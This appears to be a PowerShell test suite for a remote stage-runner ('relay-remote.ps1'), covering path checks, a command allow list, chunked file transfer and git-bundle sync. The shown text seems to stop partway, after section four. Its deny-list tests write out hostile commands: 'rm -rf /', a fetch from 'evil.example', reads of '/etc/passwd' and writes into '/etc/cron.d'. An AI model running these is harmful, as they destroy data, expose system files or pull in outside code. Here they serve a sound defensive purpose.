# Tests for stages on another machine (T-050, D-089): relay-remote.ps1 (placement, the second allow list, the byte transport,
# the git-bundle sync out and back, the remote stage start, the marker, connection loss, resume) and the hooks in
# ai-relay.ps1 / relay-lanes.ps1 / relay-runresume.ps1 / relay-report.ps1. Run:
#   powershell -ExecutionPolicy Bypass -File tests\relay-remote.tests.ps1
# No machine, no hc, no network: a stub plays hc and a machine whose files are a temp folder; its `exec` runs the allowed git
# commands for real against a temp clone. The user's relay-defaults.json and `hc machine ls` are never read or written.
$ErrorActionPreference = 'Stop'
$root = Split-Path $PSScriptRoot -Parent
$script:pass = 0; $script:fail = 0
function Check([string]$name, $got, $want) {
  if ("$got" -ceq "$want") { $script:pass++; Write-Host "  ok   $name" -ForegroundColor DarkGreen }
  else { $script:fail++; Write-Host "  FAIL $name`n       got:  $got`n       want: $want" -ForegroundColor Red }
}
$tmp = Join-Path ([IO.Path]::GetTempPath()) ("relay-remote-test-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
$utf8 = New-Object System.Text.UTF8Encoding($false)
$realDefaults = Join-Path $root 'relay-defaults.json'
$realBefore = $(if (Test-Path $realDefaults) { (Get-FileHash -LiteralPath $realDefaults).Hash } else { '' })

. (Join-Path $root 'relay-select.ps1')
. (Join-Path $root 'relay-teams.ps1')
. (Join-Path $root 'relay-config.ps1')
. (Join-Path $root 'relay-machines.ps1')
. (Join-Path $root 'relay-remote.ps1')

function Fwd([string]$p) { return $p.Replace([string][char]92, '/') }
function Git([string]$dir, [string[]]$a) { $r = Invoke-MachineProcess 'git' (@('-C', $dir) + $a) 120; if ($r.code -ne 0) { throw "git $($a -join ' ') in $dir failed: $($r.err)" }; return $r.out.Trim() }
function Put([string]$path, [string]$text) { $d = Split-Path -Parent $path; if (-not (Test-Path -LiteralPath $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }; [IO.File]::WriteAllText($path, $text, $utf8) }
function Commit-File([string]$dir, [string]$rel, [string]$text, [string]$msg) {
  Put (Join-Path $dir $rel) $text
  [void](Git $dir @('add', '--', $rel)); [void](Git $dir @('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '-m', $msg))
  return (Git $dir @('rev-parse', 'HEAD'))
}

# ---- the fake machine ----
$script:fm = $null
function New-FakeMachine([string]$name) {
  $base = Join-Path $tmp ("machine-" + [guid]::NewGuid().ToString('N').Substring(0, 6))
  New-Item -ItemType Directory -Path $base -Force | Out-Null
  return @{ name = $name; base = $base; down = $false; calls = (New-Object System.Collections.ArrayList); runs = (New-Object System.Collections.ArrayList); gets = 0
            termState = 'live'; chunksRead = 0; corrupt = $false; cut = $false; failWrite = $false
            statusLimit = 0; extraStatus = '' }
}
function Invoke-FakeExec($fm, [string[]]$argv) {
  $prog = $argv[0]; $rest = @($argv | Select-Object -Skip 1)
  if ($prog -eq 'git') {
    $r = Invoke-MachineProcess 'git' $rest 300
    $reply = @{ code = $r.code; out = $r.out; err = $r.err }
    if ($r.code -eq 0 -and (($rest | Select-Object -Skip 2) -join ' ') -eq 'status --porcelain -uall') {
      $reply.out += $fm.extraStatus
      if ($fm.statusLimit) {
        $reply.out = @(($reply.out -split "`r?`n") | Select-Object -First $fm.statusLimit) -join "`n"
        $reply.err = '[hc] output cut: kept the first 8 MB of stdout, 1 MB of stderr'
      }
    }
    return $reply
  }
  if ($prog -eq 'rm') { Remove-Item -LiteralPath $rest[1] -Force -ErrorAction SilentlyContinue; return @{ code = 0; out = ''; err = '' } }
  if ($prog -eq 'dd') {
    $kv = @{}; foreach ($x in $rest) { if ($x -match '^([a-z]+)=(.*)$') { $kv[$Matches[1]] = $Matches[2] } }
    if ($kv.ContainsKey('bs')) {
      $fm.chunksRead++
      $b = [IO.File]::ReadAllBytes([string]$kv.if); $bs = [int]$kv.bs; $skip = [int]$kv.skip
      $start = $bs * $skip; $len = [Math]::Max(0, [Math]::Min($bs, $b.Length - $start))
      $o = New-Object byte[] $len; if ($len) { [Array]::Copy($b, $start, $o, 0, $len) }
      if ($fm.corrupt -and $o.Length) { $o[0] = [byte](($o[0] + 1) % 256) }
      $res = @{ code = 0; out = $o; err = '' }
      if ($fm.cut) { $res.err = '[hc] output cut: kept the first 8 MB of stdout, 1 MB of stderr' }
      return $res
    }
    $src = [IO.File]::ReadAllBytes([string]$kv.if)
    if ($kv.ContainsKey('oflag')) { $fs = [IO.File]::Open([string]$kv.of, 'Append'); $fs.Write($src, 0, $src.Length); $fs.Dispose() } else { [IO.File]::WriteAllBytes([string]$kv.of, $src) }
    return @{ code = 0; out = ''; err = '' }
  }
  return @{ code = 127; out = ''; err = "$prog not found" }
}
$script:rmtHcStub = {
  param($a, $stdin)
  $fm = $script:fm; $a = @($a)
  [void]$fm.calls.Add(($a -join ' '))
  if ($fm.down) { return @{ code = 1; out = ''; err = '{"error":{"kind":"unreachable","message":"cannot reach the machine"}}' } }
  switch ($a[0]) {
    'exec' { $i = [array]::IndexOf($a, '--'); return (Invoke-FakeExec $fm @($a[($i + 1)..($a.Count - 1)])) }
    'file' {
      $path = $a[-1]
      if ($a[1] -eq 'write') {
        if ($fm.failWrite) { return @{ code = 1; out = ''; err = '{"error":{"kind":"io","message":"disk full"}}' } }
        $bytes = [byte[]]@(); if ($null -ne $stdin) { $bytes = [byte[]]$stdin }
        if ($fm.corrupt -and $bytes.Length -gt 3 -and $path -match '\.bundle') { $bytes = [byte[]]$bytes.Clone(); $bytes[2] = [byte](($bytes[2] + 1) % 256) }
        $d = Split-Path -Parent $path; if (-not (Test-Path -LiteralPath $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
        [IO.File]::WriteAllBytes($path, $bytes)
        return @{ code = 0; out = ('{"bytes":' + $bytes.Length + ',"path":"' + $path + '"}'); err = '' }
      }
      if (Test-Path -LiteralPath $path -PathType Leaf) { return @{ code = 0; out = [IO.File]::ReadAllText($path); err = '' } }
      return @{ code = 3; out = ''; err = '{"error":{"kind":"not_found","message":"no such file"}}' }
    }
    'run' { [void]$fm.runs.Add(($a -join ' ')); $argvAfter = [array]::IndexOf($a, '--'); $fm.lastRunArgv = @($a[($argvAfter + 1)..($a.Count - 1)]); return @{ code = 0; out = ('{"address":"' + $fm.name + '/t7"}'); err = '' } }
    'get' { $fm.gets++; return @{ code = 0; out = ('{"state":"' + $fm.termState + '"}'); err = '' } }
    'kill' { return @{ code = 0; out = ''; err = '' } }
    'rm' { return @{ code = 0; out = ''; err = '' } }
  }
  return @{ code = 2; out = ''; err = "stub: unknown hc call $($a -join ' ')" }
}

# ---- repos: an origin, this PC's clone ("run folder"), and the machine's clone ----
function New-World {
  $w = @{}
  $seed = Join-Path $tmp ("seed-" + [guid]::NewGuid().ToString('N').Substring(0, 6))
  New-Item -ItemType Directory -Path $seed -Force | Out-Null
  [void](Git $seed @('init', '-q', '-b', 'main'))
  [void](Git $seed @('config', 'user.name', 't')); [void](Git $seed @('config', 'user.email', 't@t'))
  # (as in a real project: the root .gitignore does NOT name .ai/relay/; on this PC the engine's own .ai/relay/.gitignore
  # = * keeps it out of git, and a machine's clone has nothing of the kind. A seed that ignored .ai/relay/ hid F2.)
  [void](Commit-File $seed '.gitignore' "ignored.txt`n" 'ignore')
  [void](Commit-File $seed 'a.txt' "one`n" 'a')
  $origin = $seed + '-origin.git'
  [void](Invoke-MachineProcess 'git' @('clone', '-q', '--bare', $seed, $origin) 120)
  $w.local = $seed + '-local'; $w.machine = $seed + '-machine'
  [void](Invoke-MachineProcess 'git' @('clone', '-q', $origin, $w.local) 120)
  [void](Invoke-MachineProcess 'git' @('clone', '-q', $origin, $w.machine) 120)
  foreach ($d in @($w.local, $w.machine)) { [void](Git $d @('config', 'user.name', 't')); [void](Git $d @('config', 'user.email', 't@t')) }
  Put (Join-Path $w.local '.ai/relay/.gitignore') "*`r`n"   # what ai-relay.ps1 writes in the run folder
  $w.fm = New-FakeMachine 'vps'
  $w.m = [pscustomobject]@{ name = 'vps'; may = 'roles'; roles = @('tester'); maxLanes = 2; repoPath = (Fwd $w.machine) }
  $script:fm = $w.fm
  $script:rmtLog.Clear()
  return $w
}
# What an agent on the machine does in a stage: a commit, a leftover, the marker.
function Fake-Stage($w, [string]$slug, [int]$n, [string]$file, [string]$text, [switch]$Leftover) {
  $wt = (Get-RemoteWorktree $w.m $slug)
  $fileAt = Join-Path $wt $file
  [void](Commit-File $wt $file $text "stage $n")
  if ($Leftover) { Put (Join-Path $wt 'notes-left.txt') "left`n"; Put (Join-Path $wt 'ignored.txt') "ignored`n" }
  Put (Join-Path $wt ".ai/relay/stage-$n.done") "claude-cli/fake`nPASS`n"
}

try {
  # ---------- 1. paths and the allow list ----------
  Write-Host "`n[1] paths and the allow list"
  Check 'plain path ok' (Test-RemotePath '/home/me/app') 'True'
  Check 'windows-style stand-in path ok' (Test-RemotePath 'C:/Users/me/app') 'True'
  Check 'path with a space refused (N1)' (Test-RemotePath '/home/me/my app') 'False'
  Check 'path with .. refused' (Test-RemotePath '/home/me/../etc') 'False'
  Check 'path with $ refused' (Test-RemotePath '/home/me/$(x)') 'False'
  Check 'relative path refused' (Test-RemotePath 'app') 'False'
  Check 'Test-MachinePath (the check) refuses a space too (N1)' (Test-MachinePath '/home/me/my app') 'False'
  $sha = 'a' * 40; $sha2 = 'b' * 40
  $repo = '/home/me/app'; $wt = '/home/me/app-relay/lane-1'; $tm = '/home/me/app/.git/relay-tmp'
  $okShapes = @(
    @('git', '-C', $repo, 'worktree', 'add', '-B', 'relay/lane-1', $wt, $sha),
    @('git', '-C', $wt, 'merge', '--ff-only', $sha),
    @('git', '-C', $repo, 'fetch', "$tm/out-x.bundle", '+refs/relay/out/x:refs/relay/in/x'),
    @('git', '-C', $wt, 'bundle', 'create', "$tm/back-x.bundle", 'relay/x', "^$sha"),
    @('git', '-C', $wt, 'bundle', 'create', "$tm/back-x.bundle", 'relay/x'),
    @('git', '-C', $wt, 'rev-parse', 'HEAD'), @('git', '-C', $wt, 'status', '--porcelain'), @('git', '-C', $wt, 'add', '-A'),
    @('git', '-C', $wt, 'status', '--porcelain', '-uall'),
    @('git', '-C', $wt, '-c', 'user.name=ai-relay', '-c', 'user.email=ai@localhost', 'commit', '-m', '[relay] stage 4 leftovers on vps', '-q'),
    @('git', 'hash-object', "$tm/out-x.bundle"), @('git', '-C', $repo, 'cat-file', '-e', "$sha^{commit}"),
    @('git', '-C', $repo, 'worktree', 'remove', $wt),
    @('dd', "if=$tm/x.bundle", 'bs=4194304', 'skip=2', 'count=1', 'status=none'),
    @('dd', "if=$tm/x.bundle.p0", "of=$tm/x.bundle", 'status=none'),
    @('dd', "if=$tm/x.bundle.p1", "of=$tm/x.bundle", 'oflag=append', 'conv=notrunc', 'status=none'),
    @('rm', '-f', "$tm/x.bundle"), @('rm', '-f', "$wt/.ai/relay/stage-3.done"))
  $i = 0; foreach ($s in $okShapes) { $i++; Check "allowed shape $i`: $($s[0..([Math]::Min(5, $s.Count - 1))] -join ' ')" (Test-MachineWorkAllowed $s) 'True' }
  $bad = @(
    @('sh', '-c', 'rm -rf /'), @('bash', '-c', 'x'), @('git', '-C', $repo, 'push', 'origin', 'main'), @('git', '-C', $repo, 'reset', '--hard'),
    @('git', '-C', $repo, 'config', 'user.name', 'x'), @('git', '-C', $repo, 'clean', '-fdx'), @('git', '-C', $repo, 'checkout', '-f', 'main'),
    @('git', '-C', '/home/me/my app', 'rev-parse', 'HEAD'), @('git', '-C', '/home/me/../etc', 'rev-parse', 'HEAD'), @('git', '-C', '-x', 'rev-parse', 'HEAD'),
    @('git', '-C', $repo, 'worktree', 'add', '-f', '-B', 'x', $wt, $sha), @('git', '-C', $repo, 'worktree', 'remove', '--force', $wt),
    @('git', '-C', $repo, 'worktree', 'add', '-B', '-x', $wt, $sha), @('git', '-C', $repo, 'worktree', 'add', '-B', 'x', $wt, 'main'),
    @('git', '-C', $wt, 'merge', 'main'), @('git', '-C', $wt, 'merge', '--ff-only', 'main'),
    @('git', '-C', $wt, '-c', 'user.name=ai-relay', '-c', 'user.email=ai@localhost', 'commit', '-m', 'any other message', '-q'),
    @('git', '-C', $wt, '-c', 'core.hooksPath=/tmp/x', 'rev-parse', 'HEAD'),
    @('git', '-C', $repo, 'fetch', 'https://evil.example/x.git', 'refs/relay/out/x:refs/relay/in/x'), @('git', '-C', $repo, 'fetch', "$tm/out-x.bundle", 'refs/heads/main:refs/heads/main'),
    @('git', '-C', $wt, 'bundle', 'create', '/etc/x.bundle', 'relay/x'), @('git', 'hash-object', '/etc/passwd'),
    @('dd', 'if=/etc/passwd', "of=$tm/x", 'status=none'), @('dd', "if=$tm/x", 'of=/etc/cron.d/x', 'status=none'), @('dd', "if=$tm/x", "of=$tm/y", 'conv=sync', 'status=none'),
    @('rm', '-f', '/home/me/app/a.txt'), @('rm', '-rf', $tm), @('rm', '-f', "$tm/../x"), @('rm', '-f', "$tm/a b"),
    @('cat', "$tm/x"), @('curl', 'http://x'), @('base64', "$tm/x"), @('git'),
    # D-090: only the forced relay refspec is sent; rm -f outside the temp folder = exactly a stage's .done marker
    @('git', '-C', $repo, 'fetch', "$tm/out-x.bundle", 'refs/relay/out/x:refs/relay/in/x'), @('git', '-C', $repo, 'fetch', "$tm/out-x.bundle", '++refs/relay/out/x:refs/relay/in/x'),
    @('git', '-C', $repo, 'fetch', "$tm/out-x.bundle", '+refs/heads/main:refs/relay/in/x'), @('git', '-C', $repo, 'fetch', "$tm/out-x.bundle", '+refs/relay/out/x:refs/heads/main'),
    @('git', '-C', $wt, 'status', '--porcelain', '-uall', '--ignored'), @('git', '-C', $wt, 'status', '--porcelain', '-uno'), @('git', '-C', $wt, 'STATUS', '--porcelain'),
    @('rm', '-f', "$wt/.ai/relay/protocol.md"), @('rm', '-f', "$wt/.ai/relay/stage-3.done.x"), @('rm', '-f', "$wt/stage-3.done"),
    @('rm', '-f', "$wt/.ai/relay/../relay/stage-1.done"), @('rm', '-f', "$wt/.ai/relay/stage-x.done"), @('rm', '-f', "$wt/.ai/relay/STAGE-1.DONE"),
    @('rm', '-rf', "$wt/.ai/relay/stage-1.done"), @('rm', '-f', "$wt/.ai/relay/stage-1.done", "$wt/.ai/relay/stage-2.done"))
  $i = 0; foreach ($s in $bad) { $i++; Check "refused shape $i`: $(@($s | Select-Object -First 5) -join ' ')" (Test-MachineWorkAllowed $s) 'False' }
  $threw = $false; try { [void](Invoke-MachineWork 'vps' @('sh', '-c', 'x')) } catch { $threw = $true }
  Check 'Invoke-MachineWork throws before hc is called for a command off the list' $threw 'True'
  $w0 = New-World; $before = $script:fm.calls.Count
  $threw = $false; try { [void](Invoke-MachineWork 'vps' @('git', '-C', '/a b', 'status', '--porcelain')) } catch { $threw = $true }
  Check '... and no hc call was made' ($script:fm.calls.Count - $before) 0
  $src = [IO.File]::ReadAllText((Join-Path $root 'relay-remote.ps1'))
  Check 'relay-remote.ps1 never names a shell as a command' ([regex]::Matches($src, "(?i)'(sh|bash|zsh|cmd|cmd\.exe|powershell|pwsh)'\s*,\s*'-(c|Command|command)'").Count) 0
  Check 'relay-remote.ps1 has no param block (D-088)' ([regex]::IsMatch($src, '(?m)^param\s*\(')) 'False'
  Check 'no Join-Path for a remote path (remote paths are joined with /)' ([regex]::Matches($src, 'Join-Path \$\(?(wt|repo|tmp|m\.repoPath)').Count) 0
  Check 'the name rule of Find-Secrets and Test-SecretName agree' $(
    $fn = [Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'ai-relay.ps1'), [ref]$null, [ref]$null).FindAll({ param($n) $n -is [Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Find-Secrets' }, $true) | Select-Object -First 1
    $rx = [regex]::Match($fn.Extent.Text, "\`$nameRx = '([^']+)'").Groups[1].Value
    $same = $true; foreach ($n in @('.env', '.env.local', 'a/b/x.key', 'k.pem', 'id_rsa', 'sub/id_ed25519', 'credentials.json', 'x.pfx', 'a.p12', 'src/app.ts', 'environment.md', 'monkey.txt', 'docs/key.md')) { if ([regex]::IsMatch($n, $rx) -ne (Test-SecretName $n)) { $same = $false } }
    $same) 'True'

  # ---------- 2. placement ----------
  Write-Host "`n[2] placement"
  $vpsR = [pscustomobject]@{ name = 'vps'; may = 'roles'; roles = @('tester'); maxLanes = 0; repoPath = '/home/me/app' }
  $vpsL = [pscustomobject]@{ name = 'big'; may = 'lanes'; roles = @(); maxLanes = 2; repoPath = '/srv/app' }
  $script:machineOk = @{}; $script:rmtLane = ''
  Check 'no settings: this PC' ($null -eq (Get-StageMachine 'tester' 'check' @())) 'True'
  Check 'settings but no run-start check: this PC' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsR))) 'True'
  $script:machineOk['vps'] = @{ ok = $false; why = 'x' }
  Check 'a machine that failed its check: this PC' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsR))) 'True'
  $script:machineOk['vps'] = @{ ok = $true; why = '' }
  Check 'may roles + roles [tester]: the tester goes' ((Get-StageMachine 'tester' 'check' @($vpsR)).name) 'vps'
  Check 'the executor stays here' ($null -eq (Get-StageMachine 'executor' 'build' @($vpsR))) 'True'
  Check 'a role of kind check named qc goes (legacy kind key)' ((Get-StageMachine 'qc' 'check' @($vpsR)).name) 'vps'
  Check 'a reviewer stays here' ($null -eq (Get-StageMachine 'reviewer' 'judge' @($vpsR))) 'True'
  Check 'a may-lanes machine takes no single stage' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsL))) 'True'
  $script:machineOk['big'] = @{ ok = $true; why = '' }
  Check 'a may-lanes machine still takes no single stage when ready' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsL))) 'True'
  $script:rmtLane = 'big'
  Check 'a lane child (-LaneMachine big): every role goes there' ((Get-StageMachine 'executor' 'build' @($vpsL, $vpsR)).name) 'big'
  Check '... also a role it would not take as a roles machine' ((Get-StageMachine 'planner' 'plan' @($vpsL, $vpsR)).name) 'big'
  $script:rmtLane = 'ghost'
  Check 'a lane child whose machine is not in the list: this PC' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsR))) 'True'
  $script:rmtLane = 'big'
  Check 'team video: always here' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsL) 'video')) 'True'
  $packDir = Join-Path $tmp 'pack'; Put (Join-Path $packDir 'team.json') '{ "name": "x", "studio": { "folders": ["a"] } }'
  Check 'a pack with studio: always here' ($null -eq (Get-StageMachine 'tester' 'check' @($vpsL) 'clips' $packDir)) 'True'
  $packDir2 = Join-Path $tmp 'pack2'; Put (Join-Path $packDir2 'team.json') '{ "name": "x" }'
  Check 'a pack without studio may go' ((Get-StageMachine 'tester' 'check' @($vpsL) 'clips' $packDir2).name) 'big'
  $script:rmtLane = ''
  # run-start check with a stubbed Invoke-MachineCheck result
  function Invoke-MachineCheck([string]$name, [string]$homeDir = '', [string]$folder = '') { if ($name -eq 'bad') { return @{ exit = 2; headline = "Machine 'bad' answers, but is not ready: 1 thing(s) missing."; steps = @('Install git on the machine') } }; return @{ exit = 0; headline = "Machine '$name' is ready"; steps = @() } }
  $script:machineOk = @{}
  $said = @(Initialize-RemoteMachines '' @([pscustomobject]@{ name = 'good'; may = 'lanes' }, [pscustomobject]@{ name = 'bad'; may = 'roles' }))
  Check 'run start: a ready machine is usable' $script:machineOk['good'].ok 'True'
  Check 'run start: a machine not ready is not' $script:machineOk['bad'].ok 'False'
  Check 'run start: one line for the one not used, with the first step' (@($said -match 'machine bad is not used in this run: .*First step: Install git').Count -eq 1) 'True'
  $script:rmtLane = 'good'; $script:machineOk = @{}
  [void](Initialize-RemoteMachines '' @([pscustomobject]@{ name = 'good'; may = 'lanes' }, [pscustomobject]@{ name = 'bad'; may = 'roles' }))
  Check 'a lane child trusts its run relay: its machine ok, no check' ($script:machineOk['good'].ok -and -not $script:machineOk['bad'].ok) 'True'
  $script:rmtLane = ''
  # lane slots
  $script:machineOk = @{ big = @{ ok = $true }; vps = @{ ok = $true } }
  Check 'lane slot: a free machine' ((Get-LaneMachineSlot @() @($vpsL, $vpsR)).name) 'big'
  $recs = @([pscustomobject]@{ machine = 'big'; state = 'running' })
  Check 'lane slot: one of two used, still free' ((Get-LaneMachineSlot $recs @($vpsL)).name) 'big'
  $recs = @([pscustomobject]@{ machine = 'big'; state = 'running' }, [pscustomobject]@{ machine = 'big'; state = 'merging' })
  Check 'lane slot: maxLanes 2 used up' ($null -eq (Get-LaneMachineSlot $recs @($vpsL))) 'True'
  $recs = @([pscustomobject]@{ machine = 'big'; state = 'running' }, [pscustomobject]@{ machine = 'big'; state = 'done' }, [pscustomobject]@{ machine = ''; state = 'running' })
  Check 'lane slot: finished lanes and local lanes do not count' ((Get-LaneMachineSlot $recs @($vpsL)).name) 'big'
  Check 'lane slot: a may-roles machine takes no lane' ($null -eq (Get-LaneMachineSlot @() @($vpsR))) 'True'
  $script:machineOk = @{ big = @{ ok = $false } }
  Check 'lane slot: a machine that failed its check takes none' ($null -eq (Get-LaneMachineSlot @() @($vpsL))) 'True'
  $script:machineOk = @{ big = @{ ok = $true } }
  Check 'lane slot: team video takes none' ($null -eq (Get-LaneMachineSlot @() @($vpsL) 'video')) 'True'
  $script:machineOk = @{}
  Remove-Item Function:\Invoke-MachineCheck -ErrorAction SilentlyContinue
  . (Join-Path $root 'relay-machines.ps1')

  # ---------- 3. the byte transport ----------
  Write-Host "`n[3] the byte transport"
  $w = New-World; $m = $w.m; $tm = Get-RemoteTemp $m
  $bytes = New-Object byte[] 2500; (New-Object Random 11).NextBytes($bytes)
  for ($i = 0; $i -lt 256; $i++) { $bytes[$i] = [byte]$i }
  $f1 = Join-Path $tmp 'payload.bin'; [IO.File]::WriteAllBytes($f1, $bytes)
  $script:rmtChunk = 4194304
  $r = Send-MachineFile 'vps' $f1 "$tm/p.bundle"
  Check 'one-piece file: ok' $r.ok 'True'
  Check '... byte for byte (CRLF, NUL, 0x1a inside)' ((Get-FileHash -LiteralPath (Join-Path $w.machine '.git/relay-tmp/p.bundle')).Hash) ((Get-FileHash -LiteralPath $f1).Hash)
  $script:rmtChunk = 1000
  $script:fm.calls.Clear()
  $r = Send-MachineFile 'vps' $f1 "$tm/q.bundle"
  Check 'a file in 3 pieces (chunk 1000): ok' $r.ok 'True'
  Check '... joined byte for byte' ((Get-FileHash -LiteralPath (Join-Path $w.machine '.git/relay-tmp/q.bundle')).Hash) ((Get-FileHash -LiteralPath $f1).Hash)
  Check '... three writes, the pieces joined by dd (one create, two appends), the pieces removed' (@($script:fm.calls | Where-Object { $_ -match '^file write' }).Count.ToString() + '/' + @($script:fm.calls | Where-Object { $_ -match 'oflag=append' }).Count + '/' + @(Get-ChildItem (Join-Path $w.machine '.git/relay-tmp') -Filter 'q.bundle.p*').Count) '3/2/0'
  $script:rmtChunk = 1250
  $r = Send-MachineFile 'vps' $f1 "$tm/r.bundle"
  Check 'an exact multiple of the chunk (2 x 1250): ok, no empty piece' ($r.ok -and (Get-Item (Join-Path $w.machine '.git/relay-tmp/r.bundle')).Length -eq 2500) 'True'
  $script:rmtChunk = 1000
  $script:fm.corrupt = $true
  $r = Send-MachineFile 'vps' $f1 "$tm/c.bundle"
  Check 'a changed byte in transit: error, not ok' $r.ok 'False'
  Check '... says so' ($r.why -match 'arrived changed') 'True'
  $script:fm.corrupt = $false
  $r = Receive-MachineFile 'vps' "$tm/q.bundle" (Join-Path $tmp 'back1.bin')
  Check 'receive in pieces: ok' $r.ok 'True'
  Check '... byte for byte' ((Get-FileHash -LiteralPath (Join-Path $tmp 'back1.bin')).Hash) ((Get-FileHash -LiteralPath $f1).Hash)
  Check '... three pieces read' $script:fm.chunksRead 3
  $script:fm.corrupt = $true
  $r = Receive-MachineFile 'vps' "$tm/q.bundle" (Join-Path $tmp 'back2.bin')
  Check 'receive: a changed byte is an error and no file is left' ((-not $r.ok) -and -not (Test-Path (Join-Path $tmp 'back2.bin'))) 'True'
  $script:fm.corrupt = $false; $script:fm.cut = $true
  $r = Receive-MachineFile 'vps' "$tm/q.bundle" (Join-Path $tmp 'back3.bin')
  Check 'receive: hc cutting the output (over 8 MB) is an error' ((-not $r.ok) -and $r.why -match 'cut') 'True'
  $script:fm.cut = $false
  $r = Receive-MachineFile 'vps' "$tm/none.bundle" (Join-Path $tmp 'back4.bin')
  Check 'receive: a file that is not there is an error' $r.ok 'False'
  $threw = $false; try { [void](Send-MachineFile 'vps' $f1 '/etc/x') } catch { $threw = $true }
  Check 'send outside the temp folder throws' $threw 'True'
  $threw = $false; try { [void](Send-MachineText 'vps' "$($w.m.repoPath)/a.txt" 'x') } catch { $threw = $true }
  Check 'a text write into the tracked tree throws (only .ai/relay and the temp folder)' $threw 'True'
  $script:fm.down = $true
  $r = Send-MachineFile 'vps' $f1 "$tm/d.bundle"
  Check 'a machine that cannot be reached: not ok, unreachable' ((-not $r.ok) -and $r.unreachable) 'True'
  $script:fm.down = $false; $script:fm.failWrite = $true
  $r = Send-MachineFile 'vps' $f1 "$tm/d.bundle"
  Check 'a write that fails for another reason: not ok, not "unreachable"' ((-not $r.ok) -and -not $r.unreachable) 'True'
  $script:fm.failWrite = $false; $script:rmtChunk = 4194304
  Check 'unreachable is decided by hc kind or no answer' ((Test-MachineUnreachable @{ code = 1; out = ''; err = '{"error":{"kind":"needs_login"}}' }).ToString() + (Test-MachineUnreachable @{ code = -1; out = ''; err = '' }) + (Test-MachineUnreachable @{ code = 3; out = ''; err = '{"error":{"kind":"not_found"}}' }) + (Test-MachineUnreachable @{ code = 1; out = 'machine unreachable (screen text)'; err = '' })) 'TrueTrueFalseFalse'

  # ---------- 4. out and back: the round trip ----------
  Write-Host "`n[4] sync out and back"
  $w = New-World; $m = $w.m; $slug = 'run-1'; $wt = Get-RemoteWorktree $m $slug
  # planted files: secrets and an ignored file in BOTH repos (untracked in the local one, so they cannot travel)
  foreach ($d in @($w.local, $w.machine)) { Put (Join-Path $d '.env') "TOKEN=x`n"; Put (Join-Path $d 'x.key') "k`n"; Put (Join-Path $d 'x.pem') "p`n"; Put (Join-Path $d 'ignored.txt') "i`n" }
  [void](Git $w.local @('config', 'user.name', 't'))
  $h0 = Commit-File $w.local 'feature.txt' "f1`n" 'feature 1'
  $texts = @{ 'protocol.md' = "# protocol`n"; 'lanes/T-1.md' = "note`n" }
  $o = Sync-StageOut $m $w.local 1 $slug $texts
  Check 'out (first, the machine has the origin base): ok' $o.ok 'True'
  Check '... the worktree exists on the machine at this PC''s commit' (Git $wt @('rev-parse', 'HEAD')) $h0
  Check '... on its own branch relay/<slug>' (Git $wt @('rev-parse', '--abbrev-ref', 'HEAD')) "relay/$slug"
  Check '... the feature file is there' (Test-Path (Join-Path $wt 'feature.txt')) 'True'
  Check '... the git-ignored files went by file write (protocol.md)' ([IO.File]::ReadAllText((Join-Path $wt '.ai/relay/protocol.md'))) "# protocol`n"
  Check '... and the lane note' (Test-Path (Join-Path $wt '.ai/relay/lanes/T-1.md')) 'True'
  Check '... the incremental base was the origin''s default branch (not a full bundle)' ($o.sent) 'True'
  Check '... refs/relay/machines/vps/last is the sent commit' (Git $w.local @('rev-parse', 'refs/relay/machines/vps/last')) $h0
  Check '... the temp bundle on the machine is removed' (@(Get-ChildItem (Join-Path $w.machine '.git/relay-tmp') -Filter '*.bundle' -ErrorAction SilentlyContinue).Count) 0
  Check '... the local temp bundle is removed' (@(Get-ChildItem ([IO.Path]::GetTempPath()) -Filter 'relay-*-out-*.bundle' -ErrorAction SilentlyContinue).Count) 0
  Check '... .env, x.key, x.pem and the ignored file did not travel (not in the machine worktree)' ((@('.env', 'x.key', 'x.pem', 'ignored.txt') | Where-Object { Test-Path (Join-Path $wt $_) }).Count) 0
  $giThere = Join-Path $wt '.ai/relay/.gitignore'
  Check '... F2: the machine worktree ignores the relay''s own files (.ai/relay/.gitignore = *, written there)' $(if (Test-Path -LiteralPath $giThere) { [IO.File]::ReadAllText($giThere) } else { '(missing)' }) "*`n"
  Check '... F2: so git there sees none of .ai/relay/ (protocol.md, the lane note)' ((Git $wt @('status', '--porcelain', '-uall')) -match '\.ai/relay') 'False'
  Fake-Stage $w $slug 1 'tested.txt' "result`n" -Leftover
  $b = Sync-StageBack $m $w.local $o 1
  Check 'back: ok' $b.ok 'True'
  Check '... the stage''s commit is on this PC''s branch (fast-forwarded)' (Git $w.local @('log', '-1', '--format=%s')) '[relay] stage 1 leftovers on vps'
  Check '... the stage commit before it' (((Git $w.local @('log', '-2', '--format=%s')) -split "`n")[-1]) 'stage 1'
  Check '... tested.txt is in the local folder' (Test-Path (Join-Path $w.local 'tested.txt')) 'True'
  Check '... the leftover notes-left.txt came back, committed on the machine' (Test-Path (Join-Path $w.local 'notes-left.txt')) 'True'
  Check '... the ignored file never moved' (Get-Content (Join-Path $w.local 'ignored.txt') -Raw).Trim() 'i'
  Check '... a note says what was committed' (@($b.notes -match 'leftover file\(s\) were committed on vps').Count -eq 1) 'True'
  $tree = @((Git $w.local @('ls-tree', '-r', '--name-only', 'HEAD')) -split "`n")
  Check '... no secret or ignored file in the commits that came back' ((@('.env', 'x.key', 'x.pem', 'ignored.txt') | Where-Object { $tree -contains $_ }).Count) 0
  $cameNames = @((Git $w.local @('log', '--format=', '--name-only', "$h0..HEAD")) -split "`n" | Where-Object { $_ })
  Check '... F2: the leftovers commit holds notes-left.txt and nothing of .ai/relay/' ((@((Git $w.local @('show', '--format=', '--name-only', 'HEAD')) -split "`n") -contains 'notes-left.txt') -and -not (@($cameNames) -match '^\.ai/relay/').Count) 'True'
